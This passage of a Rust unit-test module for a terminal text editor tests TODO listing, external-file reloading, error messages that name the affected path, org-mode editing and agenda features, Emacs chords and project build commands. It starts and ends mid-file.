        app.todo_tree_key(KeyEvent::new(KeyCode::Down, KeyModifiers::NONE));
        app.todo_tree_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
        assert!(app.todo_tree.is_none(), "jumping closes the tree");
        assert!(
            app.editor
                .active_tab()
                .and_then(|t| t.path.clone())
                .is_some_and(|p| p.ends_with("a.rs"))
        );
        assert_eq!(app.editor.cursor_line(), 1, "the first TODO is on line 2");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn todo_tree_reports_when_there_is_nothing() {
        let dir = vix_fileops::user_dirs::temp_dir()
            .join(format!("vix-todotree-empty-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("a.rs"), "fn f() {}\n").unwrap();
        let mut app = App::new(dir.clone(), Settings::default());
        app.run_action("tools.todo_tree");
        assert!(app.todo_tree.is_none());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn todo_finder_lists_comment_tags() {
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-todo-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("a.rs"),
            "fn f() {}\n// TODO: wire it up\nlet todos = 1; // not a tag\n",
        )
        .unwrap();
        std::fs::write(dir.join("b.rs"), "// FIXME broken\n").unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.build_file_index();
        app.run_action("tools.todo_finder");
        let ps = app.workspace_search.as_ref().expect("workspace search");
        assert_eq!(ps.hits.len(), 2);
        assert!(
            ps.hits
                .iter()
                .any(|h| h.display.contains("TODO: wire it up"))
        );
        assert!(ps.hits.iter().any(|h| h.display.contains("FIXME broken")));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn external_change_reloads_clean_buffer() {
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-reload-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("note.txt");
        std::fs::write(&path, "original\n").unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.open_path(&path, false);
        app.poll_file_changes(); // first sighting records the mtime, no action

        // Change the file on disk, then force the next poll to see a difference
        // (seed an old stored mtime so the test doesn't depend on clock resolution).
        std::fs::write(&path, "changed externally\n").unwrap();
        app.disk_mtimes
            .insert(path.clone(), std::time::SystemTime::UNIX_EPOCH);
        app.last_disk_poll = None; // bypass the throttle
        app.poll_file_changes();

        let text = app.editor.active_tab().unwrap().text();
        assert!(
            text.contains("changed externally"),
            "clean buffer reloaded: {text:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// T656: a reload goes through the open-time guard -- a file that grew
    /// past the size limit is not read, the buffer keeps its text, and a
    /// warning says why.
    #[test]
    fn external_change_past_the_size_limit_keeps_the_buffer_and_warns() {
        let dir = vix_fileops::user_dirs::temp_dir()
            .join(format!("vix-reload-big-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("note.txt");
        std::fs::write(&path, "original\n").unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.open_path(&path, false);
        app.editor.max_text_bytes = 32;
        app.poll_file_changes();

        std::fs::write(&path, "x".repeat(256)).unwrap();
        app.disk_mtimes
            .insert(path.clone(), std::time::SystemTime::UNIX_EPOCH);
        app.last_disk_poll = None;
        let warnings_before = app
            .messages
            .items
            .iter()
            .filter(|m| m.level == Level::Warn)
            .count();
        app.poll_file_changes();

        assert_eq!(app.editor.active_tab().unwrap().text(), "original\n");
        let warnings_after = app
            .messages
            .items
            .iter()
            .filter(|m| m.level == Level::Warn)
            .count();
        assert_eq!(
            warnings_after,
            warnings_before + 1,
            "the refusal is reported"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn revert_discards_unsaved_edits() {
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-revert-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("note.txt");
        std::fs::write(&path, "original\n").unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.open_path(&path, false);
        let area = app.layout.editor;
        app.editor.insert_str("edited ", area);
        assert!(app.editor.active_tab().unwrap().dirty);

        app.run_action("file.revert");
        let tab = app.editor.active_tab().unwrap();
        assert_eq!(tab.text(), "original\n", "buffer reverted to disk contents");
        assert!(!tab.dirty, "reverted buffer is clean");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn revert_failure_names_the_path_not_just_the_error() {
        // T539 (Run H): this used to wrongly reuse `msg.open_failed` ("Open
        // failed: ...") for a revert, and neither key named the file.
        let dir = vix_fileops::user_dirs::temp_dir()
            .join(format!("vix-revertfail-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("gone.txt");
        std::fs::write(&path, "original\n").unwrap();
        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.open_path(&path, false);
        std::fs::remove_file(&path).unwrap(); // now revert's own read fails
        app.run_action("file.revert");
        let text = app
            .messages
            .items
            .last()
            .map_or_default(|m| m.text.as_str());
        assert!(
            text.contains("gone.txt"),
            "names the specific file, not just the error: {text:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn rename_failure_names_both_the_old_and_new_path() {
        // T539 (Run H): the old message named neither path.
        let dir = vix_fileops::user_dirs::temp_dir()
            .join(format!("vix-renamefail-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("gone.txt");
        std::fs::write(&path, "content\n").unwrap();
        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.open_path(&path, false);
        std::fs::remove_file(&path).unwrap(); // now the rename's source is gone
        app.rename_file("renamed.txt");
        let text = app
            .messages
            .items
            .last()
            .map_or_default(|m| m.text.as_str());
        assert!(
            text.contains("gone.txt") && text.contains("renamed.txt"),
            "names both the old and new path: {text:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn open_failure_names_the_path_not_just_the_error() {
        // T539 (Run H): `msg.open_failed` had no `%{path}`.
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-openfail-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.open_path(&dir.join("does-not-exist.txt"), false);
        let text = app
            .messages
            .items
            .last()
            .map_or_default(|m| m.text.as_str());
        assert!(
            text.contains("does-not-exist.txt"),
            "names the specific file, not just the error: {text:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    #[cfg(unix)]
    fn save_failure_names_the_path_not_just_the_error() {
        use std::os::unix::fs::PermissionsExt as _;
        // T539 (Run H): `msg.save_failed` had no `%{path}`.
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-savefail-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("locked.txt");
        std::fs::write(&path, "original\n").unwrap();
        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.open_path(&path, false);
        let area = app.layout.editor;
        app.editor.insert_str("x", area);
        // Block both the atomic write and its fallback the same way T535's
        // own test does: unwritable directory, read-only file.
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o444)).unwrap();
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o555)).unwrap();
        app.run_action("file.save");
        let _ = std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o755));
        let _ = std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o644));
        let text = app
            .messages
            .items
            .last()
            .map_or_default(|m| m.text.as_str());
        assert!(
            text.contains("locked.txt"),
            "names the specific file, not just the error: {text:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    #[cfg(unix)]
    fn delete_failure_names_the_path_not_just_the_error() {
        use std::os::unix::fs::PermissionsExt as _;
        // T539 (Run H): `msg.delete_failed` had no `%{path}` — with several
        // files selected, a mid-batch failure gave no way to tell which one.
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-delfail-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("locked.txt");
        std::fs::write(&path, "content\n").unwrap();
        let mut app = App::new(dir.clone(), Settings::default());
        app.settings.explorer_delete = "hard".to_string(); // plain fs::remove_file, not trash
        app.confirm = Some(Confirm {
            message: String::new(),
            paths: vec![path],
            kind: ConfirmKind::Delete,
        });
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o555)).unwrap();
        app.confirm_key(KeyEvent::new(KeyCode::Char('y'), KeyModifiers::NONE));
        let _ = std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o755));
        let text = app
            .messages
            .items
            .last()
            .map_or_default(|m| m.text.as_str());
        assert!(
            text.contains("locked.txt"),
            "names the specific file, not just the error: {text:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn insert_file_inserts_contents_at_cursor() {
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-insfile-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("snippet.txt"), "SNIPPET\n").unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.run_action("file.insert_file");
        let prompt = app.prompt.take().expect("insert-file prompt opened");
        assert!(matches!(prompt.kind, PromptKind::InsertFile));

        // Accept the prompt with a workspace-relative path.
        app.insert_file_at_cursor("snippet.txt");
        let text = app.editor.active_tab().unwrap().text();
        assert!(text.contains("SNIPPET"), "file contents inserted: {text:?}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn org_schedule_tags_property_and_date_shift() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor.new_tab_with_content("* One\nbody\n* Two\n");
        app.org_plan("SCHEDULED", "2026-08-05");
        let text = app.editor.active_tab().unwrap().text();
        assert!(
            text.contains("* One\nSCHEDULED: <2026-08-05 Wed>"),
            "{text:?}"
        );

        app.editor
            .active_tab_mut()
            .unwrap()
            .editor
            .set_cursor_line(1); // onto the planning line
        app.run_action("org.date_up");
        let text = app.editor.active_tab().unwrap().text();
        assert!(text.contains("SCHEDULED: <2026-08-06 Thu>"), "{text:?}");

        app.editor
            .active_tab_mut()
            .unwrap()
            .editor
            .set_cursor_line(0);
        app.org_set_tags("work urgent");
        app.org_set_property("Effort 2h");
        let text = app.editor.active_tab().unwrap().text();
        assert!(text.contains("* One :work:urgent:"), "{text:?}");
        assert!(
            text.contains(":PROPERTIES:\n:Effort: 2h\n:END:"),
            "{text:?}"
        );
        // An invalid date is refused with a status note, not applied.
        app.org_plan("DEADLINE", "not-a-date");
        assert!(!app.editor.active_tab().unwrap().text().contains("DEADLINE"));
    }

    #[test]
    fn org_new_heading_and_navigation() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor
            .new_tab_with_content("* One\nbody\n** Child\n* Two\n");
        app.run_action("org.new_heading");
        let text = app.editor.active_tab().unwrap().text();
        assert_eq!(text.split('\n').nth(1), Some("* "), "sibling inserted");

        app.run_action("org.nav.next");
        let line = app.editor.active_tab().unwrap().editor.cursor_line();
        assert_eq!(line, 3, "next heading is the child");
        app.run_action("org.nav.up");
        let line = app.editor.active_tab().unwrap().editor.cursor_line();
        assert_eq!(line, 1, "up goes to the parent headline");
    }

    #[test]
    fn org_refile_chooser_moves_subtree_under_target() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor
            .new_tab_with_content("* One\n** Task\nbody\n* Two\n");
        app.editor
            .active_tab_mut()
            .unwrap()
            .editor
            .set_cursor_line(1);
        app.run_action("org.refile");
        let chooser = app.chooser.refile().expect("refile chooser");
        // Candidates exclude the subtree being moved.
        let labels: Vec<&str> = chooser.targets.iter().map(|(_, l)| l.as_str()).collect();
        assert_eq!(labels, ["One", "Two"], "source subtree excluded");
        app.refile_chooser_key(KeyEvent::new(KeyCode::Down, KeyModifiers::NONE));
        app.refile_chooser_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
        assert!(app.chooser.refile().is_none(), "chooser closed");
        let text = app.editor.active_tab().unwrap().text();
        let two = text.find("* Two").expect("target present");
        let task = text.find("** Task").expect("subtree present");
        assert!(task > two, "task refiled under Two: {text:?}");
    }

    #[test]
    fn org_sparse_todo_folds_non_matching_subtrees() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor
            .new_tab_with_content("* TODO Ship\nbody\n* Notes\nplain\n");
        app.run_action("org.sparse.todo");
        let tab = app.editor.active_tab().unwrap();
        assert!(!tab.editor.is_line_hidden(1), "TODO body visible");
        assert!(tab.editor.is_line_hidden(3), "non-TODO body hidden");
        // Show All clears the sparse tree.
        app.run_action("editor.unfold_all");
        let tab = app.editor.active_tab().unwrap();
        assert!(!tab.editor.is_line_hidden(3));
    }

    #[test]
    fn org_footnote_roundtrip_in_buffer() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor.new_tab_with_content("some text\n");
        app.editor.active_tab_mut().unwrap().editor.set_cursor(4);
        app.run_action("org.footnote");
        let text = app.editor.active_tab().unwrap().text();
        assert!(text.starts_with("some[fn:1] text"), "{text:?}");
        assert!(text.contains("* Footnotes"), "{text:?}");
        // From the reference, the action jumps to the definition line.
        app.editor.active_tab_mut().unwrap().editor.set_cursor(5); // inside "[fn:1]"
        app.run_action("org.footnote");
        let tab = app.editor.active_tab().unwrap();
        let line = tab.editor.cursor_line();
        let def_line = tab
            .text()
            .split('\n')
            .position(|l| l.starts_with("[fn:1]"))
            .expect("definition line");
        assert_eq!(line, def_line, "jumped to the definition");
    }

    #[test]
    fn org_follow_internal_link_jumps_to_headline() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor
            .new_tab_with_content("[[*Two][go]]\n* One\n* Two\n");
        app.editor.active_tab_mut().unwrap().editor.set_cursor(2); // inside the link
        app.run_action("org.link.follow");
        let line = app.editor.active_tab().unwrap().editor.cursor_line();
        assert_eq!(line, 2, "cursor jumped to the Two headline");
    }

    #[test]
    fn org_follow_web_link_actually_stores_the_url_on_the_clipboard() {
        // T542 (Run H): this used to call the bare `vix_clipboard::set`
        // directly and unconditionally show "Copied ... to the clipboard"
        // regardless of its result -- now routed through the editor's
        // fallback-aware `copy_to_clipboard`, so something is always genuinely
        // stored (real clipboard, else the in-memory register) rather than
        // the message merely claiming so.
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor
            .new_tab_with_content("[[https://example.com][site]]\n");
        app.editor.active_tab_mut().unwrap().editor.set_cursor(2); // inside the link
        app.run_action("org.link.follow");
        assert!(
            app.status.contains("example.com"),
            "status reports the copied URL: {:?}",
            app.status
        );
        let stored = app
            .editor
            .active_tab()
            .unwrap()
            .editor
            .get_clipboard()
            .expect("something was actually stored, not just claimed");
        assert_eq!(stored, "https://example.com");
    }

    #[test]
    #[cfg(unix)]
    fn on_exit_reports_a_session_save_failure_not_just_a_settings_one() {
        use std::os::unix::fs::PermissionsExt as _;
        // T544 (Run H): `on_exit` used to `let _ = self.save_session();`,
        // discarding its error while the identically-shaped
        // `store_settings` call right after it was already handled
        // properly. Block the write with an unwritable parent directory
        // (same technique `vix-fileops`'s own permission tests use) so
        // `save_session` genuinely fails, not just compiles.
        let base =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-onexit-{}", std::process::id()));
        let blocked = base.join("blocked"); // session path's parent: made unwritable below
        let open = base.join("open"); // settings path's parent: stays writable
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(&blocked).unwrap();
        std::fs::create_dir_all(&open).unwrap();
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default())
            .with_session_path(blocked.join("session.toml"))
            .with_settings_path(open.join("config.toml"));
        std::fs::set_permissions(&blocked, std::fs::Permissions::from_mode(0o555)).unwrap();
        app.on_exit();
        // Restore perms first so cleanup can proceed no matter what.
        let _ = std::fs::set_permissions(&blocked, std::fs::Permissions::from_mode(0o755));
        let texts: Vec<&str> = app.messages.items.iter().map(|m| m.text.as_str()).collect();
        assert!(
            app.messages
                .items
                .iter()
                .any(|m| m.level == Level::Warn && m.text.contains("session")),
            "on_exit reported the session-save failure, not just discarding it: {texts:?}"
        );
        assert!(
            open.join("config.toml").exists(),
            "the settings save, on a separate writable path, still succeeded independently"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn org_agenda_scoping_by_file_list_and_lock() {
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-agenda-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("a.org"), "* TODO Alpha\n").unwrap();
        std::fs::write(dir.join("b.org"), "* TODO Beta\n").unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.build_file_index();

        // Default scope: every project .org file.
        assert_eq!(app.org_agenda_files().len(), 2);

        // An explicit file list narrows the scope.
        app.settings.org_agenda_files = vec!["a.org".to_string()];
        let files = app.org_agenda_files();
        assert_eq!(files.len(), 1);
        assert!(files[0].1.ends_with("a.org"), "{:?}", files[0].1);

        // The restriction lock wins over the list.
        app.open_path(&dir.join("b.org"), false);
        app.run_action("org.agenda.lock");
        let files = app.org_agenda_files();
        assert_eq!(files.len(), 1);
        assert!(files[0].1.ends_with("b.org"), "{:?}", files[0].1);

        // Unlocking falls back to the file list.
        app.run_action("org.agenda.unlock");
        let files = app.org_agenda_files();
        assert_eq!(files.len(), 1);
        assert!(files[0].1.ends_with("a.org"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    #[cfg(unix)]
    fn org_agenda_file_add_warns_but_keeps_the_change_when_persisting_fails() {
        use std::os::unix::fs::PermissionsExt as _;
        // T545 (Run H): `org_agenda_file_add`/`_remove`/`_clear` (and several
        // other sites) used to `let _ = self.store_settings();`, discarding
        // the error silently. The new shared `store_settings_or_warn` warns
        // instead -- and, since the in-memory change already happened
        // (matching every other site converted the same way), it's kept
        // regardless of whether the write succeeded.
        let base = vix_fileops::user_dirs::temp_dir()
            .join(format!("vix-agendawarn-{}", std::process::id()));
        let root = base.join("root");
        let cfg_dir = base.join("cfg"); // made unwritable below
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(&root).unwrap();
        std::fs::create_dir_all(&cfg_dir).unwrap();
        std::fs::write(root.join("a.org"), "* TODO Alpha\n").unwrap();
        let mut app = App::new(root.clone(), Settings::default())
            .with_settings_path(cfg_dir.join("config.toml"));
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.open_path(&root.join("a.org"), false);
        std::fs::set_permissions(&cfg_dir, std::fs::Permissions::from_mode(0o555)).unwrap();
        app.run_action("org.agenda.file_add");
        let _ = std::fs::set_permissions(&cfg_dir, std::fs::Permissions::from_mode(0o755));
        assert_eq!(app.settings.org_agenda_files.len(), 1);
        assert!(
            app.settings.org_agenda_files[0].ends_with("a.org"),
            "the in-memory change took effect regardless of the write failure: {:?}",
            app.settings.org_agenda_files
        );
        let texts: Vec<&str> = app.messages.items.iter().map(|m| m.text.as_str()).collect();
        assert!(
            app.messages
                .items
                .iter()
                .any(|m| m.level == Level::Warn && m.text.contains("settings")),
            "the write failure was reported, not discarded: {texts:?}"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn org_edit_src_roundtrip_applies_edited_body() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor
            .new_tab_with_content("* H\n#+begin_src rust\nlet x = 1;\n#+end_src\n");
        app.editor
            .active_tab_mut()
            .unwrap()
            .editor
            .set_cursor_line(2);
        let tabs_before = app.editor.tabs.len();
        app.run_action("org.edit_src");
        assert_eq!(app.editor.tabs.len(), tabs_before + 1, "dedicated tab");
        assert_eq!(
            app.editor.active_tab().unwrap().text(),
            "let x = 1;\n",
            "body extracted"
        );
        app.editor
            .active_tab_mut()
            .unwrap()
            .editor
            .set_content("let x = 2;\n");
        app.run_action("org.edit_src");
        assert_eq!(app.editor.tabs.len(), tabs_before, "dedicated tab closed");
        let text = app.editor.active_tab().unwrap().text();
        assert!(
            text.contains("#+begin_src rust\nlet x = 2;\n#+end_src"),
            "body written back: {text:?}"
        );
    }

    #[test]
    fn org_column_view_opens_interactive_overlay_and_edits_the_real_buffer() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor
            .new_tab_with_content("* TODO [#1] Ship :work:\n** Sub\n");
        app.editor.active_tab_mut().unwrap().path = Some(PathBuf::from("test.org"));
        let tabs_before = app.editor.tabs.len();
        app.run_action("org.column_view");
        assert!(app.edit.column_view().is_some(), "overlay opened");
        assert_eq!(app.editor.tabs.len(), tabs_before, "no new tab created");

        // Move to the Sub row's TODO column and cycle it: the key must edit
        // the real active tab's buffer text, not a detached copy.
        app.column_view_key(KeyEvent::new(KeyCode::Down, KeyModifiers::NONE));
        app.column_view_key(KeyEvent::new(KeyCode::Right, KeyModifiers::NONE));
        app.column_view_key(KeyEvent::new(KeyCode::Char('n'), KeyModifiers::NONE));
        let text = app.editor.active_tab().unwrap().text();
        assert!(text.contains("** TODO Sub"), "{text:?}");

        app.column_view_key(KeyEvent::new(KeyCode::Char('q'), KeyModifiers::NONE));
        assert!(app.edit.column_view().is_none(), "q closes the overlay");
    }

    #[test]
    fn org_column_view_no_org_buffer_warns_and_does_not_open() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor.new_tab_with_content("plain text\n");
        app.run_action("org.column_view");
        assert!(app.edit.column_view().is_none());
    }

    #[test]
    fn org_column_view_export_still_produces_the_old_style_table() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor
            .new_tab_with_content("* TODO [#1] Ship :work:\n** Sub\n");
        app.run_action("org.column_view_export");
        let table = app.editor.active_tab().unwrap().text();
        assert!(table.starts_with("| ITEM | TODO | PRIORITY | TAGS |"));
        assert!(
            table.contains("| Ship | TODO | [#1] | :work: |"),
            "{table:?}"
        );
    }

    #[test]
    fn org_columns_dblock_insert_and_update_round_trip() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor
            .new_tab_with_content("* Project\n** TODO Task One\n** DONE Task Two\n");
        app.editor.active_tab_mut().unwrap().path = Some(PathBuf::from("proj.org"));
        app.editor
            .active_tab_mut()
            .unwrap()
            .editor
            .set_cursor_line(0);
        app.org_columns_insert_dblock("local");
        let text = app.editor.active_tab().unwrap().text();
        assert!(text.contains("#+BEGIN: columnview :id local"), "{text:?}");
        assert!(
            text.contains("Task One") && text.contains("Task Two"),
            "{text:?}"
        );
        assert!(text.contains("#+END:"), "{text:?}");

        // Editing a headline, then updating the dblock in place, must pick
        // up the change.
        let t = app.editor.active_tab_mut().unwrap();
        let edited = t.text().replace("Task One", "Task One Renamed");
        t.editor.set_content(&edited);
        let line = edited
            .lines()
            .position(|l| l.starts_with("#+BEGIN:"))
            .unwrap();
        t.editor.set_cursor_line(line);
        app.org_columns_update_dblock();
        let updated = app.editor.active_tab().unwrap().text();
        assert!(updated.contains("Task One Renamed"), "{updated:?}");
    }

    #[test]
    fn emacs_c_c_x_chords_dispatch_extended_org_family() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor.new_tab_with_content("* Task\n");
        // `C-c C-x` arms the third-key prefix instead of dispatching.
        assert!(app.emacs_c_chord_key(KeyEvent::new(KeyCode::Char('x'), KeyModifiers::CONTROL)));
        assert_eq!(
            app.emacs_chord,
            EmacsChord::CtrlCCtrlX,
            "C-c C-x arms the extended family"
        );
        app.emacs_chord = EmacsChord::None;
        // `C-c C-x a` toggles the ARCHIVE tag.
        assert!(app.emacs_c_x_chord_key(KeyEvent::new(KeyCode::Char('a'), KeyModifiers::NONE)));
        let text = app.editor.active_tab().unwrap().text();
        assert!(text.contains(":ARCHIVE:"), "{text:?}");
        // `C-c .` (a non-ctrl second key) inserts a timestamp.
        assert!(app.emacs_c_chord_key(KeyEvent::new(KeyCode::Char('.'), KeyModifiers::NONE)));
        let text = app.editor.active_tab().unwrap().text();
        assert!(text.contains('<') && text.contains('>'), "{text:?}");
    }

    #[test]
    #[cfg(feature = "tasks")]
    fn project_compile_resolves_cargo_build_and_confirms_before_running() {
        let dir = vix_fileops::user_dirs::temp_dir()
            .join(format!("vix-proj-compile-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("Cargo.toml"), "[package]\nname = \"x\"\n").unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.run_action("project.compile");
        let prompt = app.prompt.as_ref().expect("project compile prompt");
        assert!(matches!(prompt.kind, PromptKind::ProjectCommand));
        assert_eq!(prompt.input, "cargo build");

        // Accepting runs the (possibly-edited) command, caches it as the new
        // resolved `compile` command, and pushes it onto that slot's history
        // and the project's last-command-of-any-kind.
        app.accept_prompt();
        assert!(
            app.running_command.is_some(),
            "accepting the prompt started the run pipeline"
        );
        assert_eq!(
            app.project_command_cache.compile.as_deref(),
            Some("cargo build")
        );
        assert_eq!(app.project_history.compile, vec!["cargo build".to_string()]);
        assert_eq!(app.project_last_command.as_deref(), Some("cargo build"));

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    #[cfg(feature = "tasks")]
    fn project_discard_command_cache_clears_only_the_cache() {
        let dir = vix_fileops::user_dirs::temp_dir()
            .join(format!("vix-proj-discard-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join(".vix")).unwrap();
        std::fs::write(dir.join("Cargo.toml"), "[package]\nname = \"x\"\n").unwrap();
        std::fs::write(dir.join(".vix/project.toml"), "compile = \"make\"\n").unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.ensure_project_session_loaded();
        app.project_command_cache.compile = Some("cargo build --release".to_string());
        app.project_history.compile = vec!["cargo build".to_string()];

        app.run_action("project.discard_command_cache");

        // The cache is cleared…
        assert!(app.project_command_cache.compile.is_none());
        // …but history…
        assert_eq!(app.project_history.compile, vec!["cargo build".to_string()]);
        // …and the `.vix/project.toml` override are untouched.
        let override_text = std::fs::read_to_string(dir.join(".vix/project.toml")).unwrap();
        assert_eq!(override_text, "compile = \"make\"\n");

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    #[cfg(feature = "tasks")]
    fn project_test_at_point_runs_the_test_under_cursor_without_a_prompt() {
        let dir = vix_fileops::user_dirs::temp_dir()
            .join(format!("vix-proj-test-at-point-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor.new_tab_with_content(
            "fn helper() {}\n\n#[test]\nfn it_works() {\n    assert!(true);\n}\n",
        );
        app.editor.active_tab_mut().unwrap().path = Some(dir.join("src/lib.rs"));
        app.editor
            .active_tab_mut()
            .unwrap()
            .editor
            .set_cursor_line(4); // the `assert!(true);` line

        app.run_action("project.test_at_point");
